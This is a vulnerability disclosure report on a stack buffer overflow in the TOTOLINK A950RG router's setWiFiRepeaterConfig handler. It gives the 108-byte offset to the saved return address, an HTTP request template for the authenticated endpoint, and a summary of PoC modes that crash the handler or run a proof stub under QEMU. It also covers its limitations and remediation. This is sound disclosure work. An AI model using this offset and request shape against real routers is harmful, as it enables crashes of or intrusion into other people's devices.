# Report 01 — setWiFiRepeaterConfig apcliKey Stack-based Buffer Overflow (A950RG)

| Field | Details |
|---|---|
| Vendor | TOTOLINK |
| Product | A950RG |
| Firmware | V4.1.2cu.5268_B20221104 |
| SHA-256 | `fcf25f006f30575abb7356f0dd4325c4c952bd77f76b98166fbeb0de6c3d2c4f` |
| Binary | `/lib/cste_modules/wireless.so` |
| Function | `wireless.so:setWiFiRepeaterConfig` |
| CWE | CWE-121 |
| Auth required | Yes — valid web session |
| CVSS 3.1 | 7.2 — AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H (HIGH) |
| Firmware download | https://www.totolink.tw/support_view/A950RG |

## Summary

`wireless.so:setWiFiRepeaterConfig` copies the request field `apcliKey` into a stack buffer with an unbounded `strcpy` when the WEP key format `0` branch is selected. The copy starts at `sp+0x200` and the saved return address is at `sp+0x26c`, so 108 bytes of input reach it. With `108*A + BBBB`, the exact vendor handler returned to `0x42424242` under QEMU. An authenticated attacker can corrupt the stack of the management service and control the saved return address.

## Root Cause

### Vulnerability — unbounded `strcpy` of `apcliKey`

```
POST /cgi-bin/cstecgi.cgi  {"topicurl":"setting/setWiFiRepeaterConfig", "apcliKeyFormat":"0", ...}
  -> apcliKey (attacker-controlled)
  -> wireless.so:setWiFiRepeaterConfig (Ghidra 0x1286c)
  -> strcpy(sp+0x200, apcliKey)        (Ghidra 0x13100)
  -> saved $ra at sp+0x26c overwritten (offset 108)
```

- Function frame: `sp-0x270`; saved `$ra` at `sp+0x26c`; overwrite distance `0x6c` (108 bytes).
- No stack-cookie check or bounded copy is present in the function.
- `cstecgi.cgi` and `wireless.so` declare an executable stack (`PT_GNU_STACK RWE`).
- The web UI (`web_cste/opmode.asp`) posts `setting/setWiFiRepeaterConfig` with a session token; the topic is not token-exempt, so a valid session is required.

## PoC

### Environment

- Vendor firmware rootfs executed under QEMU user-mode in a disposable, rootless sandbox.
- The vulnerable handler is invoked directly from the exact vendor module, with request and AP-MIB APIs backed by test fixtures.
- Loopback-only / private network namespace; no physical or internet-facing router was contacted.

### Step 1 — Benign control

```sh
python3 poc/repro_repeater_apclikey_overflow_qemu.py 0
```

Short WEP key `abcde`: the handler returns normally.

### Step 2 — Saved return address overwrite

```sh
python3 poc/repro_repeater_apclikey_overflow_qemu.py 3
```

`apcliKey = 108*"A" + "BBBB"`. QEMU GDB stops on SIGSEGV:

```
r31 = 0x42424242
pc  = 0x42424242
```

### Step 3 — Execution after the overflow (harness-assisted)

```sh
python3 poc/repro_repeater_apclikey_overflow_qemu.py 4
```

A null-free MIPS proof stub placed in `apcliKey` is executed after the handler returns and prints `RPT_EXEC_OK`. In this mode the harness supplies the stack address of the destination buffer (debugger-equivalent calibration).

### Request shape

The handler is reached through the authenticated management endpoint:

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json
Cookie: SESSION_ID=<valid-session>

{"topicurl":"setting/setWiFiRepeaterConfig","token":"<valid-session>","apcliSsid":"research-ssid","apcliBssid":"00:11:22:33:44:55","apcliChannel":"1","apcliAuthMode":"WEP","apcliEncrypType":"WEP","apcliKeyFormat":"0","apcliKey":"<108 bytes> + <return address>","operationMode":"2","wifiIdx":"0"}
```

### Oracle scripts

| File | Purpose |
|---|---|
| `poc/repro_repeater_apclikey_overflow_qemu.py` | Exact-module harness: benign control (mode 0), `$ra` overwrite (mode 3), proof-stub execution (mode 4) |

## Impact

- Stack memory corruption in the management service, with control of the saved return address.
- Denial of service of the request handler.
- Because the stack is executable and no stack canary is present, arbitrary code execution in the context of the service is a plausible outcome.

**Preconditions:** valid web session; access to the management interface.

## Validation

| Item | Status |
|---|---|
| Environment | QEMU user-mode, isolated sandbox (exact vendor module) |
| Reproduction level | Handler-level (direct invocation of the vulnerable function) |
| Full HTTP path | Not demonstrated |
| Network isolation | Loopback-only / private namespace |
| Controls | Benign short key returns normally |
| Data | Synthetic only |
| Physical device tested | No |
| Evidence artifacts | `poc/repro_repeater_apclikey_overflow_qemu.py` |

## Limitations

- Reproduced at handler level; the request was not delivered end-to-end through lighttpd, the CGI dispatcher and session validation.
- The code-execution step (mode 4) uses harness-supplied stack addresses; reliable exploitation on a physical device was not demonstrated.
- The privilege level of the service process on a physical device was not verified.

## Remediation

1. Replace `strcpy`/`strcat`/`sprintf` with bounded variants (`snprintf`, `strlcpy`) sized to the destination.
2. Reject inputs longer than the documented field length on the server side before copying.
3. Build with stack protector, non-executable stack and ASLR.
4. Restrict the management interface to trusted networks.

## Credit

- Please credit: doanmanhducz (Dokja Doan)
